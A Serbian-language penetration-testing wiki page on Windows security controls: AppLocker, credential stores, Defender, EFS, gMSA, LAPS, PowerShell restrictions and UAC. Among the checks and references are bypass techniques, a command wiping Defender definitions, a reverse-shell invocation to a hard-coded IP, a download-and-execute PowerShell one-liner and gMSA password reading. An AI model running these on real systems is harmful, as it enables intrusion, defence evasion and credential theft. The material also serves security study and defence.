# <span class="translation-source-anchor" id="windows-security-controls"></span>Bezbednosne kontrole u Windowsu

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker политика

Бела листа апликација је списак одобрених софтверских апликација или извршних датотека које смеју да буду присутне на систему и да се покрећу на њему. Циљ је да се окружење заштити од штетног малвера и неодобреног софтвера који није у складу са конкретним пословним потребама организације.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) је Мајкрософтово **решење за белу листу апликација** које системским администраторима омогућава контролу над тим **које апликације и датотеке корисници могу да покрећу**. Омогућава **детаљну контролу** над извршним датотекама, скриптама, инсталационим датотекама програма Windows, DLL датотекама, упакованим апликацијама и инсталационим пакетима апликација.\
Организације често **блокирају cmd.exe и PowerShell.exe** и онемогућавају писање у одређене директоријуме, **али све то може да се заобиђе**.

### <span class="translation-source-anchor" id="check"></span>Провера

Проверите које су датотеке/екстензије на црној/белој листи:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` проверава да ли су кандидати за датотеке дозвољени за одређени идентитет у складу са AppLocker смерницом. Тестирајте налог чији ће токен покренути садржај, јер правила могу да се односе на кориснике или групе; `Get-AppLockerFileInformation` је такође користан за преглед путање, хеша и метаподатака издавача које правила могу да користе за подударање.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Пре него што резултат теста који означава одбијање сматрате стварном блокадом, проверите **ефективни режим примене те колекције правила** и услугу Application Identity. `AuditOnly` процењује правила, али и даље дозвољава извршавање, док `NotConfigured` није исто што и онемогућено када та колекција садржи правила.<sup>[[7]](#references)</sup> Заустављена услуга `AppIDSvc` онемогућава примену AppLocker смерница.<sup>[[9]](#references)</sup> Ове провере разликују стварно заобилажење од смернице која никада није блокирала датотеку.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

За контролисани тест извршавања упоредите евиденцију догађаја AppLocker-а: **8003/8006** значе да би EXE/DLL или скрипта/MSI били блокирани у режиму ревизије; **8004/8007** значе да су заиста блокирани. Тестирајте исту врсту датотеке и идентитет као у предвиђеном начину извршавања.<sup>[[8]](#references)</sup>

Ова путања у регистру садржи конфигурације и смернице које примењује AppLocker и омогућава увид у тренутни скуп правила која се спроводе на систему:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Zaobilaženje

- Корисне **директоријуме у које је могуће уписивати** за заобилажење AppLocker смерница: Ако AppLocker дозвољава покретање било чега унутар `C:\Windows\System32` или `C:\Windows`, постоје **директоријуми у које је могуће уписивати** које можете да искористите да **заобиђете ово**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Уобичајено **поуздани** бинарни фајлови [**„LOLBAS-а“**](https://lolbas-project.github.io/) такође могу бити корисни за заобилажење AppLocker-а.
- **Лоше написана правила такође се могу заобићи**
  - На пример, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** можете било где да направите **директоријум под називом `allowed`** и он ће бити дозвољен.
  - Организације се такође често усредсређују на **блокирање извршне датотеке `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, али заборављају на **друге** [**локације извршних датотека PowerShell-а**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), као што су `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` или `PowerShell_ISE.exe`.
- **Примена DLL правила се веома ретко омогућава** због додатног оптерећења система и количине тестирања потребне да би се осигурало да ништа неће престати да ради. Зато ће **коришћење DLL-ова као скривених улазних тачака помоћи у заобилажењу AppLocker-а**.
- Можете да користите [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) или [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) да бисте **извршили PowerShell** код у било ком процесу и заобишли AppLocker. Više informacija potražite: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Складиштење акредитива

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Менаџер безбедносних налога (SAM)

Локални акредитиви се налазе у овој датотеци, а лозинке су хеширане.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Локални безбедносни ауторитет (LSA) — LSASS

**Акредитиви** (хеширани) се **чувају** у **меморији** овог подсистема ради јединствене пријаве (SSO).\
**LSA** управља локалном **безбедносном политиком** (политиком лозинки, дозволама корисника...), **аутентификацијом**, **приступним токенима**...\
LSA ће **проверити** достављене акредитиве у датотеци **SAM** (при локалној пријави) и **комуницирати** са **контролером домена** ради аутентификације корисника домена.

**Акредитиви** се **чувају** унутар **процеса LSASS**: Kerberos тикети, NT и LM хешеви, као и лозинке које се лако дешифрују.

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA тајне

LSA може да сачува неке акредитиве на диску:

- Лозинка налога рачунара у Active Directory-ју (недоступан контролер домена).
- Лозинке налога Windows услуга
- Лозинке за заказане задатке
- Остало (лозинке апликација IIS...)

### NTDS.dit

То је база података Active Directory-ја. Присутна је само на контролерима домена.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) је антивирусни програм доступан у Windows 10 и Windows 11, као и у верзијама Windows Server-а. Он **блокира** уобичајене алате за пенетрационо тестирање као што је **`WinPEAS`**. Међутим, постоје начини да се **заобиђу ове заштите**.

### <span class="translation-source-anchor" id="check-1"></span>Провера

Да бисте проверили **статус** програма **Defender** , можете да извршите PS командлет **`Get-MpComputerStatus`** (проверите вредност **`RealTimeProtectionEnabled`** да бисте сазнали да ли је активна):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Можете га и пописати помоћу:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Шифровани систем датотека (EFS)

EFS штити датотеке шифровањем помоћу **симетричног кључа** , познатог као **кључ за шифровање датотеке (FEK)**. Ovaj ključ se šifruje korisnikovim **javnim ključem** i čuva u NTFS metapodacima `$EFS` datoteke (`$LOGGED_UTILITY_STREAM`), **a ne** u običnom alternativnom toku podataka `$DATA`.<sup>[[10]](#references)</sup> Kada je potrebno dešifrovanje, odgovarajući **privatni ključ** iz korisničkog digitalnog sertifikata otključava FEK. Konfigurisani agent za oporavak podataka (DRA) ima zasebnu šifrovanu kopiju FEK-a u polju za oporavak podataka.<sup>[[13]](#references)</sup>

**Сценарији дешифровања без покретања радње од стране корисника** обухватају:

- Kada se datoteke ili fascikle premeste na sistem datoteka koji ne podržava EFS, poput [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), automatski se dešifruju.
- Šifrovane datoteke koje se šalju preko mreže pomoću protokola SMB/CIFS dešifruju se pre prenosa.

Ovaj metod šifrovanja omogućava vlasniku **transparentan pristup** šifrovanim datotekama. Međutim, samo promena lozinke vlasnika i prijavljivanje neće omogućiti dešifrovanje.

**Ključne stavke**:

- EFS koristi simetrični FEK, šifrovan javnim ključem korisnika.
- Za dešifrovanje se koristi privatni ključ korisnika za pristup FEK-u.
- Automatsko dešifrovanje se odvija pod određenim uslovima, na primer pri kopiranju na FAT32 ili prenosu preko mreže.
- Vlasnik može da pristupi šifrovanim datotekama bez dodatnih koraka.

### <span class="translation-source-anchor" id="check-efs-info"></span>Provera informacija o EFS-u

Nemojte zaključivati da se koristi EFS na osnovu lokacije `%APPDATA%\Microsoft\Protect`: tu se čuvaju glavni ključevi DPAPI-ja za mnoge funkcije Windowsa.<sup>[[19]](#references)</sup> Umesto toga, pregledajte šifrovanu datoteku komandom `cipher /c "C:\path\file"` da biste prikazali korisničke i sertifikate za oporavak. Komande `cipher /e` i `cipher /d` šifruju i dešifruju datoteke za principal koji poseduje odgovarajući privatni ključ.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Dešifrovanje EFS datoteka

Ako komanda `cipher /c` prikaže sertifikat za oporavak, a imate njegov **odgovarajući privatni ključ DRA** u PFX datoteci, uvezite tu PFX datoteku u skladište sertifikata trenutnog korisnika, a zatim dešifrujte datoteku.<sup>[[11]](#references)[[12]](#references)</sup> Novogenerisani DRA sertifikat ne može da dešifruje starije datoteke: njegov javni ključ morao je da bude uključen već prilikom šifrovanja datoteke. Pristup preko ACL-a NTFS-a ili samo resetovanje lozinke naloga ne obezbeđuju potreban privatni ključ.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Kao SYSTEM nalog

Ovaj pristup zahteva da **korisnik-žrtva** ima **pokrenut** **proces** na hostu. Ako je tako, iz sesije `meterpreter` možete da se lažno predstavite kao token procesa tog korisnika (`impersonate_token` iz `incognito`). Алтернативно, можете да `migrate` у процес корисника.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Познавање корисничке лозинке

Mimikatz може да увезе кориснички сертификат и приватни кључ, а затим да их употреби за дешифровање датотека заштићених EFS-ом.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Grupno upravljani servisni nalozi (gMSA)

Microsoft je razvio **grupno upravljane servisne naloge (gMSA)** kako bi pojednostavio upravljanje servisnim nalozima u IT infrastrukturi. Za razliku od tradicionalnih servisnih naloga za koje je često uključena opcija „**Lozinka nikada ne ističe**“, gMSA nalozi nude bezbednije rešenje kojim je lakše upravljati:

- **Аутоматско управљање лозинкама**: gMSA налози користе сложену лозинку од 240 бајтова, која се обично мења сваких 30 дана. Контролери домена изводе је помоћу KDS кључног материјала, чиме се елиминише потреба за ручним ажурирањем лозинке.<sup>[[16]](#references)[[20]](#references)</sup>
- **Poboljšana bezbednost**: Ovi nalozi ne mogu da budu zaključani i ne mogu da se koriste za interaktivno prijavljivanje, čime se povećava njihova bezbednost.
- **Podrška za više hostova**: gMSA nalozi mogu da se dele na više hostova, što ih čini idealnim za usluge koje rade na više servera.
- **Могућност покретања заказаних задатака**: За разлику од налога услуга којима се управља, gMSA подржавају покретање заказаних задатака.
- **Поједностављено управљање SPN-овима**: Систем аутоматски ажурира назив принципала услуге (SPN) када дође до промена у подацима sAMaccount рачунара или његовом DNS имену, чиме се поједностављује управљање SPN-овима.

Контролер домена при читању конструише LDAP атрибут _**msDS-ManagedPassword**_ на основу материјала лозинке изведеног из KDS-а; та вредност није независно сачувана лозинка. Обично се мења сваких 30 дана.<sup>[[20]](#references)</sup> Враћени [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **није шифрована лозинка**: његово поље `CurrentPassword` садржи лозинку у отвореном тексту.<sup>[[14]](#references)</sup> Приступ се проверава према `msDS-GroupMSAMembership`, па су обухваћени сви принципали којима су додељена права преузимања, не само администратори или хостови на којима се извршава сервис.<sup>[[15]](#references)</sup> LDAP веза мора да обезбеди поверљивост, на пример преко LDAPS-а или SASL заптивања.<sup>[[20]](#references)</sup>

За извођење лозинке ван мреже након откривања основног KDS кључа погледајте [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Ovu lozinku možete pročitati pomoću [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader):

```
/GMSAPasswordReader --AccountName jkohler
```

[**Више информација потражите у овој објави**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Такође, погледајте ову [веб-страницу](https://cube0x0.github.io/Relaying-for-gMSA/) о томе како извести **NTLM relay напад** да бисте **прочитали** **лозинку** за **gMSA** налог.<sup>[[3]](#references)</sup>

## LAPS

Приликом пописивања разликујте **застарели Microsoft LAPS** од изворне имплементације **Windows LAPS** . Windows LAPS је испоручен у ажурирањима за Windows од 11. априла 2023. и може да направи резервну копију управљане лозинке локалног администратора у **Windows Server Active Directory** или **Microsoft Entra ID**. У применама заснованим на AD-у може и да шифрује лозинке, чува историју шифрованих лозинки и управља DSRM лозинком контролера домена. Застарели MSI који се преузима је застарео у новијим верзијама Windows-а, мада Windows LAPS може да ради у режиму емулације застарелог система.<sup>[[6]](#references)</sup>

Pošto su Microsoft LAPS i Windows LAPS zasebne implementacije, utvrdite koja je primenjena pre nego što pokrenete napade specifične za atribute ili cmdlet-ove. Povezana stranica obuhvata otkrivanje, enumeraciju ACL-ova, preuzimanje, manipulaciju istekom i oporavak van mreže, bez ponavljanja tih postupaka ovde.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Ograničeni jezički režim za PS

PowerShell [**Ograničeni jezički režim**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **ograničava mnoge funkcije** potrebne za efikasno korišćenje PowerShell-a, kao što su blokiranje COM objekata, dozvoljavanje samo odobrenih .NET tipova, tokovi rada zasnovani na XAML-u, PowerShell klase i drugo.

### <span class="translation-source-anchor" id="check-2"></span>**Proverite**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Zaobilaženje

`powershell.exe -Version 2` predstavljao je zastarelo vraćanje na stariju verziju samo na računarima sa instaliranim opcionim mehanizmom PowerShell 2. Više nije uključen u ažurirana izdanja Windows 11 24H2 ni Windows Server 2025; nemojte ga smatrati aktuelnim načinom zaobilaženja CLM-a.<sup>[[17]](#references)</sup> Kada je aktivna kontrola aplikacija, PowerShell pokreće nepouzdani kôd u režimu ograničenog jezika, dok skripte kojima politika veruje mogu da se izvršavaju u režimu punog jezika.<sup>[[18]](#references)</sup>

Za starije konfiguracije možete koristiti [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Da biste ga kompajlirali, možda ćete morati** **da** _**dodate referencu**_ -> _pregledate_ ->_pregledate_ -> dodate `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` i **promenite projekat na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Direktno zaobilaženje:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Obrnuta ljuska:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Možete koristiti [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) ili [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) da **izvršite Powershell** kod u bilo kom procesu i zaobiđete ograničeni režim. Više informacija potražite: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Pravilo izvršavanja PS-a

Podrazumevano je podešeno na **restricted (ograničeno).** Glavni načini zaobilaženja ove smernice:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Više informacija možete pronaći [ovde](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfejs provajdera bezbednosne podrške (SSPI)

To je API koji se može koristiti za autentifikaciju korisnika.

SSPI je zadužen za pronalaženje odgovarajućeg protokola za dve mašine koje žele da komuniciraju. Za to se prvenstveno koristi Kerberos. SSPI zatim pregovara o tome koji će se protokol za autentifikaciju koristiti; ti protokoli za autentifikaciju nazivaju se pružaoci bezbednosne podrške (SSP), nalaze se u svakoj Windows mašini u obliku DLL-a i obe mašine moraju da podržavaju isti protokol da bi mogle da komuniciraju.

### <span class="translation-source-anchor" id="main-ssps"></span>Главни SSP-ови

- **Kerberos**: Пожељни избор
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** и **NTLMv2**: Разлози компатибилности
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: Веб-сервери и LDAP, лозинка у облику MD5 хеша
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL и TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: Користи се за преговарање о протоколу који ће се користити (Kerberos или NTLM, при чему је Kerberos подразумевани избор)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Преговарањем се може понудити више метода или само једна.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - Контрола корисничког налога

[Контрола корисничког налога (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) је функција која омогућава **захтев за сагласност за активности са повишеним привилегијама**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Zaobilaženje AppLockera i PowerShell režima ograničenog jezika](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Kako dešifrovati EFS datoteke](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Prosleđivanje autentifikacije za gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 načina za zaobilaženje smernica za izvršavanje PowerShell skripti](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Korišćenje Windows PowerShell komandnih dodataka za AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Pregled sistema Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Rad sa AppLocker pravilima](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Korišćenje pregledača događaja sa AppLockerom](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [AppLocker procesi i interakcije](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Tokovi datoteka (lokalni sistemi datoteka)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Naredba Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Naredba Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Pravljenje rezervne kopije privatnog ključa EFS agenta za oporavak](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Atribut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Bezbedni nalozi usluge kojima se upravlja u grupi](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Funkcije uklonjene iz klijentskog sistema Windows](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Koristite App Control da biste zaštitili PowerShell](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Event 4693 i glavni ključevi DPAPI-ja](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Konstrukcija atributa msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
